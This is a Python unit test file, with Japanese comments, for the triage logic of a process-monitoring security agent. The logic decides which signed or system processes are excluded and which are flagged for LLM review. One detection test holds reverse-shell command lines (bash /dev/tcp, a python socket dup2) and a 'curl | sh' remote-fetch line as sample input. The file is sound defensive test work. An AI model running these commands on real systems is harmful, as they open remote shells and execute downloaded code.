"""triage.build_digest の決定論的除外ロジックの単体テスト。

P0-1(レビュー docs/REVIEW-2026-07-12.md)の回帰テスト:
署名済み・システムディレクトリ配下のプロセスが、Windows/Linux双方で
digestから除外され、low_risk_process_count に計上されることを検証する。
"""
from __future__ import annotations

import sys
import unittest
from pathlib import Path
from types import SimpleNamespace

REPO_ROOT = Path(__file__).parent.parent
sys.path.insert(0, str(REPO_ROOT / "agent_controller"))

from schemas import ProcessInfo, Snapshot, SignatureStatus  # noqa: E402
from triage import _is_updated_system_binary, build_digest  # noqa: E402


def _proc(
    pid: int, name: str, image_path: str, signature_status: str, ppid: int = 1, command_line: str = ""
) -> ProcessInfo:
    return ProcessInfo(
        pid=pid,
        ppid=ppid,
        name=name,
        image_path=image_path,
        signature_status=SignatureStatus(signature_status),
        command_line=command_line,
    )


def _snapshot(processes: list[ProcessInfo]) -> Snapshot:
    return Snapshot(snapshot_id="snap-1", taken_at="2026-07-12T00:00:00Z", processes=processes)


def _config(patterns: list[str] | None = None, trusted_path_substrings: list[str] | None = None) -> dict:
    return {
        "triage": {
            "trust_signed_microsoft_system_binaries": True,
            "trusted_path_substrings": trusted_path_substrings or [],
            "enable_virustotal_lookup": False,
            "suspicious_command_line_patterns": patterns or [],
        }
    }


class TriageExclusionTest(unittest.TestCase):
    def test_trusted_interpreter_running_a_reverse_shell_is_not_excluded(self):
        for command in (
            "bash -c 'bash -i >& /dev/tcp/198.51.100.7/9001 0>&1'",
            "python3 -c import socket,os;s=socket.socket();os.dup2(s.fileno(),0)",
            "sh -c curl -s http://203.0.113.9/x | sh",
        ):
            with self.subTest(command=command):
                digest = build_digest(
                    _snapshot([_proc(900, "x", "/usr/bin/x", "TrustedOther", command_line=command)]), _config()
                )
                self.assertEqual(len(digest.suspicious_processes), 1)
                # 文字列の一致だけなので、自動実行の根拠にはしない。
                self.assertIn(900, digest.weak_evidence_pids)

    def test_ordinary_developer_commands_stay_excluded(self):
        for command in ("bash -c git log | shuf | head", "nc -l 8000", "curl -s http://localhost/ | jq .",
                        "python3 -c import socket;print(socket.socket())"):
            with self.subTest(command=command):
                digest = build_digest(
                    _snapshot([_proc(900, "x", "/usr/bin/x", "TrustedOther", command_line=command)]), _config()
                )
                self.assertEqual(digest.suspicious_processes, [])

    def test_binary_replaced_by_a_package_update_is_recognised(self):
        def stat(uid=0, mode=0o100755):
            return lambda path: SimpleNamespace(st_uid=uid, st_mode=mode)

        def missing(path):
            raise FileNotFoundError(path)

        updated = _proc(1, "chrome", "/opt/google/chrome/chrome (deleted)", "Unsigned")
        self.assertTrue(_is_updated_system_binary(updated, stat()))
        self.assertFalse(_is_updated_system_binary(updated, stat(uid=1000)))
        self.assertFalse(_is_updated_system_binary(updated, stat(mode=0o100777)))
        self.assertFalse(_is_updated_system_binary(updated, missing))
        for path in ("/tmp/x (deleted)", "/home/u/x (deleted)", "/usr/bin/../../tmp/x (deleted)", "/usr/bin/x"):
            self.assertFalse(_is_updated_system_binary(_proc(1, "x", path, "Unsigned"), stat()), path)

    def test_windows_trusted_microsoft_system32_is_excluded(self):
        snapshot = _snapshot([
            _proc(500, "services.exe", r"C:\Windows\System32\services.exe", "TrustedMicrosoft"),
        ])
        digest = build_digest(snapshot, _config())
        self.assertEqual(digest.low_risk_process_count, 1)
        self.assertEqual(digest.suspicious_processes, [])

    def test_linux_trusted_other_usr_bin_is_excluded(self):
        snapshot = _snapshot([
            _proc(500, "sshd", "/usr/sbin/sshd", "TrustedOther"),
        ])
        digest = build_digest(snapshot, _config())
        self.assertEqual(digest.low_risk_process_count, 1)
        self.assertEqual(digest.suspicious_processes, [])

    def test_linux_trusted_other_outside_system_dir_is_not_excluded(self):
        snapshot = _snapshot([
            _proc(500, "evil", "/home/user/evil", "TrustedOther"),
        ])
        digest = build_digest(snapshot, _config())
        self.assertEqual(digest.low_risk_process_count, 0)
        self.assertEqual(len(digest.suspicious_processes), 1)

    def test_unsigned_process_is_not_excluded(self):
        snapshot = _snapshot([
            _proc(6666, "svchost.exe", r"C:\Users\Public\svchost.exe", "Unsigned"),
        ])
        digest = build_digest(snapshot, _config())
        self.assertEqual(digest.low_risk_process_count, 0)
        self.assertEqual(len(digest.suspicious_processes), 1)
        self.assertIn("signature_status=Unsigned", digest.suspicious_processes[0].reasons)

    def test_windows_trusted_other_system32_is_excluded(self):
        # 署名は有効だがMicrosoft発行元ではないサードパーティのシステムバイナリも、
        # system32配下にあるなら除外対象になる(レビューの改善方針どおり)。
        snapshot = _snapshot([
            _proc(700, "thirdparty.sys", r"C:\Windows\System32\thirdparty.sys", "TrustedOther"),
        ])
        digest = build_digest(snapshot, _config())
        self.assertEqual(digest.low_risk_process_count, 1)
        self.assertEqual(digest.suspicious_processes, [])

    def test_suspicious_command_line_pattern_is_flagged(self):
        # P2-1: プロセスのcommand_line(永続化のcommandではなく)にも
        # suspicious_command_line_patterns が適用されること。
        # (system32配下のTrustedMicrosoftはP0-1の低リスク除外に先に吸収されてしまうため、
        # ここではあえてsystem32外・未署名のプロセスを使う)
        snapshot = _snapshot([
            _proc(
                6666, "powershell.exe", r"C:\Users\Public\powershell.exe",
                "Unsigned", command_line="powershell.exe -EncodedCommand JABzAD0A",
            ),
        ])
        config = _config(patterns=["-EncodedCommand"])
        digest = build_digest(snapshot, config)
        self.assertEqual(len(digest.suspicious_processes), 1)
        reasons = digest.suspicious_processes[0].reasons
        self.assertTrue(any("-EncodedCommand" in r for r in reasons))

    def test_trust_signed_flag_disabled_keeps_everything(self):
        snapshot = _snapshot([
            _proc(500, "services.exe", r"C:\Windows\System32\services.exe", "TrustedMicrosoft"),
        ])
        config = _config()
        config["triage"]["trust_signed_microsoft_system_binaries"] = False
        digest = build_digest(snapshot, config)
        self.assertEqual(digest.low_risk_process_count, 0)
        self.assertEqual(len(digest.suspicious_processes), 1)

    def test_kernel_thread_not_applicable_is_excluded(self):
        # 回帰テスト: Linuxのカーネルスレッド(実行ファイルを持たない=image_path空、
        # signature_status=NotApplicable)は、以前は署名チェック失敗(CheckFailed)と
        # 誤って同一視され、"no deterministic signal; needs LLM review" として
        # 毎回LLMに提示され続け、誤ってsuspend_process等を提案されるリスクがあった。
        snapshot = _snapshot([
            _proc(3, "kworker/0:1", "", "NotApplicable"),
        ])
        digest = build_digest(snapshot, _config())
        self.assertEqual(digest.low_risk_process_count, 1)
        self.assertEqual(digest.suspicious_processes, [])

    def test_kernel_thread_excluded_even_when_trust_signed_disabled(self):
        # NotApplicableは「署名の信頼判定」とは無関係(そもそも検証対象外)なので、
        # trust_signed_microsoft_system_binaries=Falseの影響を受けず常に除外される。
        snapshot = _snapshot([
            _proc(3, "kworker/0:1", "", "NotApplicable"),
        ])
        config = _config()
        config["triage"]["trust_signed_microsoft_system_binaries"] = False
        digest = build_digest(snapshot, config)
        self.assertEqual(digest.low_risk_process_count, 1)
        self.assertEqual(digest.suspicious_processes, [])

    def test_check_failed_process_is_still_flagged(self):
        # NotApplicable(実行ファイルなし)と違い、CheckFailed(権限不足等で
        # 実行ファイルを読み取れなかった)は引き続き疑わしいプロセスとして扱う。
        snapshot = _snapshot([
            _proc(6666, "mystery", "", "CheckFailed"),
        ])
        digest = build_digest(snapshot, _config())
        self.assertEqual(digest.low_risk_process_count, 0)
        self.assertEqual(len(digest.suspicious_processes), 1)
        self.assertIn("signature_status=CheckFailed", digest.suspicious_processes[0].reasons)

    def test_trusted_path_substring_excludes_unsigned_process(self):
        # 回帰テスト: npmでグローバルインストールしたclaude-codeのネイティブバイナリは
        # 未署名(Unsigned)かつシステムディレクトリ外のため、trusted_path_substringsが
        # 無いと毎回LLM審査に回り誤ってquarantine_fileされていた実際の事故に基づく。
        snapshot = _snapshot([
            _proc(
                7777, "claude",
                "/home/loki/.config/nvm/versions/node/v24.18.0/lib/node_modules/"
                "@anthropic-ai/claude-code/node_modules/@anthropic-ai/claude-code-linux-x64/claude",
                "Unsigned",
            ),
        ])
        config = _config(trusted_path_substrings=["/node_modules/@anthropic-ai/claude-code"])
        digest = build_digest(snapshot, config)
        self.assertEqual(digest.low_risk_process_count, 1)
        self.assertEqual(digest.suspicious_processes, [])

    def test_trusted_path_substring_not_matching_leaves_process_flagged(self):
        snapshot = _snapshot([
            _proc(7778, "evil", "/home/loki/downloads/evil", "Unsigned"),
        ])
        config = _config(trusted_path_substrings=["/node_modules/@anthropic-ai/claude-code"])
        digest = build_digest(snapshot, config)
        self.assertEqual(digest.low_risk_process_count, 0)
        self.assertEqual(len(digest.suspicious_processes), 1)

    def test_unsigned_only_process_is_recorded_as_weak_evidence(self):
        # P0-1回帰テスト: 署名なし以外に何の異常シグナルも無いプロセスは、
        # digest.suspicious_processesには載る(除外しすぎない)が、
        # weak_evidence_*にも記録され、main.py側で自動quarantine_file等を
        # 止める材料になる。
        snapshot = _snapshot([
            _proc(7777, "some-tool", "/home/loki/node_modules/some-package/some-tool", "Unsigned"),
        ])
        digest = build_digest(snapshot, _config())
        self.assertEqual(len(digest.suspicious_processes), 1)
        self.assertIn(7777, digest.weak_evidence_pids)
        self.assertIn("/home/loki/node_modules/some-package/some-tool", digest.weak_evidence_image_paths)

    def test_unsigned_process_with_real_anomaly_is_not_weak_evidence(self):
        # 未署名 + 親子関係の異常(svchost.exeを装うがexplorer.exeが親)がある場合は、
        # 「実質的な根拠」があるのでweak_evidenceには入らない
        # (=autonomy_levelどおり自動実行して構わない)。
        snapshot = _snapshot([
            _proc(500, "explorer.exe", r"C:\Windows\explorer.exe", "TrustedMicrosoft"),
            _proc(6666, "svchost.exe", r"C:\Users\Public\svchost.exe", "Unsigned", ppid=500),
        ])
        digest = build_digest(snapshot, _config())
        finding = next(f for f in digest.suspicious_processes if f.process.pid == 6666)
        self.assertTrue(any(r.startswith("parent process mismatch") for r in finding.reasons))
        self.assertNotIn(6666, digest.weak_evidence_pids)


if __name__ == "__main__":
    unittest.main()
